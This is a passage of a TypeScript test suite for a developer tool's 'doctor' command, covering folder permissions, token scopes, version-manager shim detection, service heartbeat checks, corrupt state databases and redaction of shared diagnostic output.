    const s = (await m.checks()).by('state.mode')
    assert.equal(s.status, 'fail')
    assert.equal(s.message, 'The state folder is not a folder.')
  })

  it('a state folder that is a link is judged by its target', async () => {
    const m = await machine({
      links: { [`${HOME}/.prowlet`]: '/data/prowlet' },
      modes: { '/data/prowlet': 0o700 },
    })
    m.files.dirs.delete(`${HOME}/.prowlet`)
    assert.equal((await m.checks()).by('state.mode').status, 'ok')
    const loose = await machine({
      links: { [`${HOME}/.prowlet`]: '/data/prowlet' },
      modes: { '/data/prowlet': 0o755 },
    })
    const s = (await loose.checks()).by('state.mode')
    assert.equal(s.status, 'fail')
    assert.ok(s.fix?.includes('the folder the link points to'))
  })

  it('writes a path in a fix with ~ and quotes odd ones', () => {
    assert.equal(
      shellPath('/home/test/.prowlet/config.toml', '/home/test'),
      '~/.prowlet/config.toml',
    )
    assert.equal(shellPath('/home/a b/.prowlet', '/home/a b'), '~/.prowlet')
    assert.equal(shellPath('/home/test/my dir/x', '/home/test'), "~/'my dir/x'")
    assert.equal(shellPath("/srv/it's/x", '/home/test'), "'/srv/it'\\''s/x'")
    assert.equal(shellPath('/srv/plain/x', '/home/test'), '/srv/plain/x')
  })

  it('a token without repo says so, and still lists the broad scopes', async () => {
    const m = await machine({ gh: ghText("'gist', 'read:org'") })
    const s = (await m.checks()).by('token.scopes')
    assert.equal(s.status, 'warn')
    assert.ok(s.message.startsWith('GitHub is signed in, but the token lacks the `repo` scope.'))
    assert.ok(s.message.includes('gist (can create and edit gists)'))
    assert.ok(!s.message.includes('not signed in'))
  })

  it('an account name that looks like an expiry is not an expiry', async () => {
    for (const login of ['expires-bob', 'expired-bob', 'token-expires']) {
      const m = await machine({
        gh: ran(
          0,
          `github.com\n  ✓ Logged in to github.com account ${login} (keyring)\n  - Token scopes: 'repo'\n`,
        ),
      })
      const e = (await m.checks()).by('signin.expiry')
      assert.equal(e.status, 'ok', login)
    }
  })

  it('doctor opens the database read-only and never for writing', async () => {
    const m = await machine()
    await m.doctor()
    assert.equal(
      m.files.writes.some((w) => w.path.endsWith('state.db')),
      false,
    )
  })
})

describe('doctor: shims by managers', () => {
  const cases: [string, string][] = [
    ['/h/.fnm/node-versions/v22/installation/bin/node', 'fnm'],
    ['/run/user/1000/fnm_multishells/123_456/bin/node', 'fnm'],
    ['/h/Library/Application Support/fnm/node-versions/v22/installation/bin/node', 'fnm'],
    ['/h/.rbenv/shims/ruby', 'rbenv'],
    ['/h/.proto/shims/node', 'proto'],
    ['/h/.proto/tools/node/22.0.0/bin/node', 'proto'],
    ['/h/.nvm/versions/node/v22.0.0/bin/claude', 'nvm'],
    ['/h/.asdf/shims/claude', 'asdf'],
    ['/h/.volta/bin/claude', 'volta'],
    ['/h/.local/share/mise/shims/node', 'mise'],
    ['/h/.local/share/mise/installs/node/22/bin/node', 'mise'],
    ['/h/.config/nvm/versions/node/v22.0.0/bin/node', 'nvm'],
    ['/h/.local/share/nvm/versions/node/v22.0.0/bin/node', 'nvm'],
  ]
  it('recognises each manager by its folder shape', () => {
    for (const [path, manager] of cases) assert.equal(managerOf(path), manager, path)
  })

  it('mise is only its own data folders, not any folder named mise', () => {
    for (const path of [
      '/h/work/mise/shims/node',
      '/h/work/mise/installs/node/22/bin/node',
      '/h/mise/shims/node',
      '/h/.mise/shims/node',
      '/h/src/.local/share/mise-fork/shims/node',
      '/h/.local/share/rtxx/shims/node',
    ]) {
      assert.equal(managerOf(path, { XDG_DATA_HOME: '/h/.local/share' }), null, path)
    }
    assert.equal(managerOf('/h/.local/share/mise/shims/node'), 'mise')
  })

  it('finds an nvm under XDG_DATA_HOME and a mise under MISE_DATA_DIR or XDG_DATA_HOME', () => {
    assert.equal(
      managerOf('/data/xdg/nvm/versions/node/v22/bin/node', { XDG_DATA_HOME: '/data/xdg' }),
      'nvm',
    )
    assert.equal(managerOf('/data/xdg/mise/shims/node', { XDG_DATA_HOME: '/data/xdg/' }), 'mise')
    assert.equal(managerOf('/opt/m/shims/node', { MISE_DATA_DIR: '/opt/m' }), 'mise')
    assert.equal(managerOf('/opt/m/installs/node/22/bin/node', { MISE_DATA_DIR: '/opt/m' }), 'mise')
    assert.equal(managerOf('/opt/m/shims/node', {}), null)
    assert.equal(managerOf('/opt/m/other/node', { MISE_DATA_DIR: '/opt/m' }), null)
  })

  it('n is only its versions folder under N_PREFIX, not any n folder or /usr/local/bin', () => {
    assert.equal(managerOf('/home/x/n/versions/node/foo/node'), null)
    assert.equal(managerOf('/usr/local/bin/node'), null)
    assert.equal(managerOf('/usr/local/bin/node', { N_PREFIX: '/usr/local' }), null)
    assert.equal(
      managerOf('/opt/n-home/n/versions/node/22.0.0/bin/node', { N_PREFIX: '/opt/n-home' }),
      'n',
    )
    assert.equal(managerOf('/opt/n-home/n/versions/node/22.0.0/bin/node'), null)
    assert.equal(managerOf('/usr/local/n/versions/node/22.0.0/bin/node'), 'n')
  })

  it('does not match folders that are merely named like a manager', () => {
    for (const path of [
      '/home/x/projects/mise/bin/claude',
      '/home/x/projects/fnm/bin/node',
      '/home/x/rtx/bin/node',
      '/home/x/nvm/notes/node',
      '/home/x/n/bin/node',
      '/home/x/proto/bin/node',
      '/home/x/.asdf-notes/shims/node',
      '/opt/homebrew/bin/node',
    ]) {
      assert.equal(managerOf(path), null, path)
    }
  })

  it('looks through a link: a claude linked into a manager folder warns', async () => {
    const m = await machine({
      links: { [`${HOME}/.local/bin/claude`]: `${HOME}/.nvm/versions/node/v22.0.0/bin/claude` },
      files: { [`${HOME}/.nvm/versions/node/v22.0.0/bin/claude`]: '' },
    })
    const s = (await m.checks()).by('shims')
    assert.equal(s.status, 'warn')
    assert.ok(s.message.startsWith("`claude` resolves into nvm's folder"))
  })

  it('a node linked into fnm warns, and n is found under N_PREFIX', async () => {
    const fnm = await machine({
      links: { [NODE]: '/home/test/.fnm/node-versions/v22/installation/bin/node' },
      files: { '/home/test/.fnm/node-versions/v22/installation/bin/node': '' },
    })
    assert.ok(
      (await fnm.checks()).by('shims').message.includes("`node` resolves into fnm's folder"),
    )
    const n = await machine({
      env: { N_PREFIX: '/opt/n-home' },
      nodePath: '/opt/n-home/bin/node',
      links: { '/opt/n-home/bin/node': '/opt/n-home/n/versions/node/22.0.0/bin/node' },
      files: { '/opt/n-home/n/versions/node/22.0.0/bin/node': '' },
    })
    const plainBin = await machine({
      env: { N_PREFIX: '/opt/n-home' },
      nodePath: '/opt/n-home/bin/node',
      files: { '/opt/n-home/n/versions': '' },
    })
    assert.equal((await plainBin.checks()).by('shims').status, 'ok')
    assert.ok((await n.checks()).by('shims').message.includes("`node` resolves into n's folder"))
  })
})

describe('doctor: the service agrees with the service commands', () => {
  it('a review claimed within the limit is life though the last pass is old; an old claim is not', async () => {
    const live = await machine({ passAgo: 30 * 60_000, reviewingAgo: 5 * 60_000 })
    const l = (await live.checks()).by('service.heartbeat')
    assert.equal(l.status, 'ok')
    assert.equal(l.message, 'The service is busy with a review.')
    const dead = await machine({ passAgo: 30 * 60_000, reviewingAgo: 7 * 3_600_000 })
    const d = (await dead.checks()).by('service.heartbeat')
    assert.equal(d.status, 'fail')
  })

  it('a review that is old by the built-in timeouts is life when [timeouts] allow it that long', async () => {
    const raised = `${GOOD_CONFIG}\n[timeouts]\nlens_minutes = 60\n`
    const live = await machine({ passAgo: 30 * 60_000, reviewingAgo: 390 * 60_000, config: raised })
    assert.equal((await live.checks()).by('service.heartbeat').status, 'ok')
    const dead = await machine({ passAgo: 30 * 60_000, reviewingAgo: 390 * 60_000 })
    assert.equal((await dead.checks()).by('service.heartbeat').status, 'fail')
  })

  it('an idle pass a minute ago is life', async () => {
    const m = await machine({ passAgo: 60_000 })
    assert.equal((await m.checks()).by('service.heartbeat').status, 'ok')
  })

  for (const platform of ['darwin', 'linux']) {
    it(`${platform}: a running service started by another PRowlet warns and is never restarted`, async () => {
      for (const started of ['older', 'other-node'] as const) {
        const m = await machine({ platform, pid: 900, started })
        const v = (await m.checks()).by('service.version')
        assert.equal(v.status, 'warn', started)
        assert.equal(v.message, 'The service is running an older PRowlet than this one.')
        assert.equal(v.fix, 'Run `prowlet restart`.')
        assert.ok(
          !m.calls.some((c) =>
            /kickstart|restart|bootstrap|bootout|daemon-reload|\benable\b/.test(c),
          ),
          m.calls.join(' | '),
        )
      }
      const same = await machine({ platform, pid: 900, started: 'same' })
      assert.equal((await same.checks()).by('service.version').status, 'ok')
      const noPid = await machine({ platform, started: 'older' })
      assert.equal(
        (await noPid.checks()).parsed.checks.some((c) => c.id === 'service.version'),
        false,
      )
    })
  }
})

describe('doctor: a state database that cannot be used', () => {
  const dir = mkdtempSync(join(tmpdir(), 'prowlet-doctor-'))
  const real = (file: string) => () => openWatchStateReadOnly(file)

  it('an empty file and a file of random bytes are one failed check, exit 1, no stack', async () => {
    try {
      const empty = join(dir, 'empty.db')
      writeFileSync(empty, '')
      const noise = join(dir, 'noise.db')
      writeFileSync(
        noise,
        Buffer.from(Array.from({ length: 4096 }, (_, i) => (i * 7919 + 13) % 251)),
      )
      for (const file of [empty, noise]) {
        const m = await machine({ reader: real(file) })
        const { by } = await m.checks()
        const c = by('state.database')
        assert.equal(c.status, 'fail', file)
        assert.equal(c.message, 'The state database does not read.')
        assert.equal(c.fix, 'Move state.db aside and run `prowlet start` to make a new one.')
        assert.equal(by('service.heartbeat').status, 'warn')
        const run = await m.doctor()
        assert.equal(run.code, 1)
        assert.equal(run.err, '')
        assert.ok(!/SQLITE|file is not a database|\n\s+at /.test(run.out), run.out)
      }
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('a database from a newer PRowlet says so, not "(error)"', async () => {
    const d2 = mkdtempSync(join(tmpdir(), 'prowlet-doctor-'))
    try {
      const file = join(d2, 'state.db')
      const store = await openWatchStore(file)
      store.close()
      const { DatabaseSync } = await import('node:sqlite')
      const db = new DatabaseSync(file)
      db.exec('PRAGMA user_version = 999')
      db.close()
      const m = await machine({ reader: real(file) })
      const { by, code } = await m.checks()
      const c = by('state.database')
      assert.equal(c.status, 'fail')
      assert.equal(c.message, 'The state database was written by a newer PRowlet.')
      assert.equal(c.fix, 'Update PRowlet.')
      assert.ok(!by('service.heartbeat').message.includes('(error)'))
      assert.equal(code, 1)
    } finally {
      rmSync(d2, { recursive: true, force: true })
    }
  })
})

describe('prowlet doctor --share', () => {
  afterEach(() => useThisComputer(NO_FACTS))

  it('takes out the whole of an address its shape does not show, and shows it on the owner’s own screen', async () => {
    const email = "o'brien/team@example.com"
    const m = await machine({
      config: GOOD_CONFIG,
      claudeStatus: ran(0, JSON.stringify({ loggedIn: true, email })),
    })
    assert.match((await m.doctor()).out, /brien/, 'control')
    const { out } = await m.doctor('--share')
    assert.doesNotMatch(out, /brien|example\.com/)
  })

  it('names no account, repository, path, address or process id', async () => {
    const m = await machine({ config: GOOD_CONFIG, pid: 4242 })
    for (const args of [['--share'], ['--share', '--json']]) {
      const { out, err } = await m.doctor(...args)
      const all = `${out}\n${err}`
      for (const line of all.split('\n'))
        assert.doesNotMatch(line, /\bocto\b|example\.com|\b4242\b/i)
      // the checks; the fixed choices under them name ~/.ssh for everyone
      assert.ok(!all.split('Your choices')[0]?.split('"choices"')[0]?.includes('~/'), all)
      assert.ok(!all.includes(HOME), all)
      assert.doesNotMatch(all, /(?<![\w.:/*-])\/[A-Za-z.]+\//)
      assert.ok(out.includes('ACCOUNT'), out)
    }
  })
})
